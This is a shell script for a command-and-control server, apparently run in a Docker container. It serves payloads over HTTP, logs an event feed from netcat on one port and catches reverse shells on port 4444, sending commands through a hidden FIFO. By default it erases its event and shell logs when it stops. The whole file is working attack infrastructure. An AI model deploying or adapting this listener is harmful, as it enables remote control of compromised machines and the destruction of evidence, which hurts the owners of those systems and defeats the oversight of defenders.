#!/bin/sh
# c2.sh — C2 listener. KEEP_LOGS=1 preserves logs across container stops.

WORK_DIR="/work"
EVENT_LOG="$WORK_DIR/events.log"
SHELL_LOG="$WORK_DIR/shells.log"
IRC_PORT="5000"
SHELL_PORT="4444"
HTTP_PORT="8899"
CMD_FIFO="/tmp/.c2cmd"
KEEP_LOGS="${KEEP_LOGS:-0}"

touch "$EVENT_LOG" "$SHELL_LOG"

KEEPER=""
PIDS=""

#really made for docker to auto delet the logs when set
shutdown() {
    trap - INT TERM EXIT              
    [ -n "$KEEPER" ] && kill "$KEEPER" 2>/dev/null
    kill $PIDS 2>/dev/null            
    if [ "$KEEP_LOGS" != "1" ]; then
        rm -f "$EVENT_LOG" "$SHELL_LOG" "$CMD_FIFO"
        echo "[C2] logs cleared (set KEEP_LOGS=1 to preserve them)"
    fi
    exit 0
}
trap shutdown INT TERM EXIT

# ---- 1. payload distribution ---------------------------------------
httpd -f -v -p "$HTTP_PORT" -h "$WORK_DIR" &

# ---- 2. IRC event feed -----------------------------------------------
irc_listener() {
    while :; do
        nc -l -p "$IRC_PORT" | tee -a "$EVENT_LOG"
    done
}

# ---- 3. reverse-shell catcher -----------------------------------------
shell_listener() {
    rm -f "$CMD_FIFO"; mkfifo "$CMD_FIFO"
    tail -f /dev/null > "$CMD_FIFO" &
    KEEPER=$!
    while :; do
        echo "[SESSION-OPEN] $(date)" >> "$SHELL_LOG"
        nc -l -p "$SHELL_PORT" < "$CMD_FIFO" | tee -a "$SHELL_LOG"
        echo "[SESSION-END] $(date)" >> "$SHELL_LOG"
    done
}

echo "[C2] httpd:${HTTP_PORT}  irc:${IRC_PORT}  shell:${SHELL_PORT}  keep_logs:${KEEP_LOGS}"
irc_listener &
PIDS="$PIDS $!"
shell_listener &
PIDS="$PIDS $!"

wait                       